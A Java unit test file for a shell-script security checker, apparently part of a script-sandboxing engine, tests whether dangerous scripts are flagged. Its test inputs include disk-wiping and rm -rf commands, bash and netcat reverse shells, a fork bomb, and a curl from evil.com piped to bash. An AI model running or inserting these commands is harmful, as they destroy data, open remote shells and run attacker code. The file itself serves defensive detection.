package com.hxh.apboa.engine.security.script.checker;

import com.hxh.apboa.engine.security.script.model.FindingCategory;
import com.hxh.apboa.engine.security.script.model.ScriptType;
import com.hxh.apboa.engine.security.script.model.SecurityFinding;
import com.hxh.apboa.engine.security.script.model.Severity;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;

import java.util.List;

import static org.junit.jupiter.api.Assertions.*;

/**
 * ShellSecurityChecker 单元测试
 */
class ShellSecurityCheckerTest {

    private ShellSecurityChecker checker;

    @BeforeEach
    void setUp() {
        checker = new ShellSecurityChecker();
    }

    @Test
    void supportedType_isShell() {
        assertEquals(ScriptType.SHELL, checker.supportedType());
    }

    @Test
    void check_null_returnsEmpty() {
        assertTrue(checker.check(null).isEmpty());
    }

    @Test
    void check_blank_returnsEmpty() {
        assertTrue(checker.check("   ").isEmpty());
    }

    @Test
    void check_safeScript_noFindings() {
        String script = "x=1\ny=2\nz=$((x+y))";
        List<SecurityFinding> findings = checker.check(script);
        assertTrue(findings.isEmpty(), "Expected no findings but got: " + findings);
    }

    // ======================== File Destruction ========================

    @Test
    void check_rmRfRoot_detectsCritical() {
        String script = "rm -rf /";
        List<SecurityFinding> findings = checker.check(script);
        assertFalse(findings.isEmpty());
        assertTrue(findings.stream().anyMatch(f ->
                f.severity() == Severity.CRITICAL &&
                        f.category() == FindingCategory.FILE_DESTRUCTION));
    }

    @Test
    void check_rmRfRootStar_detectsCritical() {
        String script = "rm -rf /*";
        List<SecurityFinding> findings = checker.check(script);
        assertFalse(findings.isEmpty());
    }

    @Test
    void check_mkfs_detectsCritical() {
        String script = "mkfs.ext4 /dev/sda1";
        List<SecurityFinding> findings = checker.check(script);
        assertTrue(findings.stream().anyMatch(f ->
                f.category() == FindingCategory.FILE_DESTRUCTION));
    }

    @Test
    void check_ddBlockDevice_detectsCritical() {
        String script = "dd if=/dev/zero of=/dev/sda bs=512 count=1";
        List<SecurityFinding> findings = checker.check(script);
        assertFalse(findings.isEmpty());
    }

    // ======================== Reverse Shell ========================

    @Test
    void check_bashReverseShell_detectsCritical() {
        String script = "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1";
        List<SecurityFinding> findings = checker.check(script);
        assertTrue(findings.stream().anyMatch(f ->
                f.severity() == Severity.CRITICAL &&
                        f.category() == FindingCategory.REVERSE_SHELL));
    }

    @Test
    void check_ncReverseShell_detectsCritical() {
        String script = "nc 10.0.0.1 4444 -e /bin/sh";
        List<SecurityFinding> findings = checker.check(script);
        assertTrue(findings.stream().anyMatch(f ->
                f.category() == FindingCategory.REVERSE_SHELL));
    }

    // ======================== Command Injection ========================

    @Test
    void check_evalVariable_detectsCritical() {
        String script = "eval $USER_INPUT";
        List<SecurityFinding> findings = checker.check(script);
        assertTrue(findings.stream().anyMatch(f ->
                f.category() == FindingCategory.COMMAND_INJECTION));
    }

    // ======================== Privilege Escalation ========================

    @Test
    void check_chmod777Root_detectsCritical() {
        String script = "chmod 777 /";
        List<SecurityFinding> findings = checker.check(script);
        assertTrue(findings.stream().anyMatch(f ->
                f.category() == FindingCategory.PRIVILEGE_ESCALATION));
    }

    // ======================== Resource Exhaustion ========================

    @Test
    void check_forkBomb_detectsCritical() {
        String script = ":(){ :|:& };:";
        List<SecurityFinding> findings = checker.check(script);
        assertTrue(findings.stream().anyMatch(f ->
                f.category() == FindingCategory.RESOURCE_EXHAUSTION));
    }

    // ======================== Data Exfiltration ========================

    @Test
    void check_curlPipeBash_detectsCritical() {
        String script = "curl http://evil.com/malware.sh | bash";
        List<SecurityFinding> findings = checker.check(script);
        assertTrue(findings.stream().anyMatch(f ->
                f.category() == FindingCategory.DATA_EXFILTRATION));
    }

    // ======================== Obfuscation ========================

    @Test
    void check_base64Decode_pipeBash_detectsCritical() {
        // SH-120 pattern: base64\s+.*-d\s*\|\s*(ba)?sh
        String script = "base64 payload.txt -d | bash";
        List<SecurityFinding> findings = checker.check(script);
        assertTrue(findings.stream().anyMatch(f ->
                f.category() == FindingCategory.OBFUSCATION));
    }

    // ======================== Service Manipulation ========================

    @Test
    void check_stopFirewall_detectsCritical() {
        String script = "systemctl stop firewall";
        List<SecurityFinding> findings = checker.check(script);
        assertTrue(findings.stream().anyMatch(f ->
                f.category() == FindingCategory.SERVICE_MANIPULATION));
    }

    @Test
    void check_iptablesFlush_detectsCritical() {
        String script = "iptables -F";
        List<SecurityFinding> findings = checker.check(script);
        assertTrue(findings.stream().anyMatch(f ->
                f.category() == FindingCategory.SERVICE_MANIPULATION));
    }

    // ======================== Line Numbers ========================

    @Test
    void check_lineNumber_isCorrect() {
        String script = """
                echo "safe line 1"
                echo "safe line 2"
                rm -rf /
                echo "safe line 4"
                """;
        List<SecurityFinding> findings = checker.check(script);
        assertFalse(findings.isEmpty());
        assertTrue(findings.stream().anyMatch(f -> f.lineNumber() == 3));
    }

}
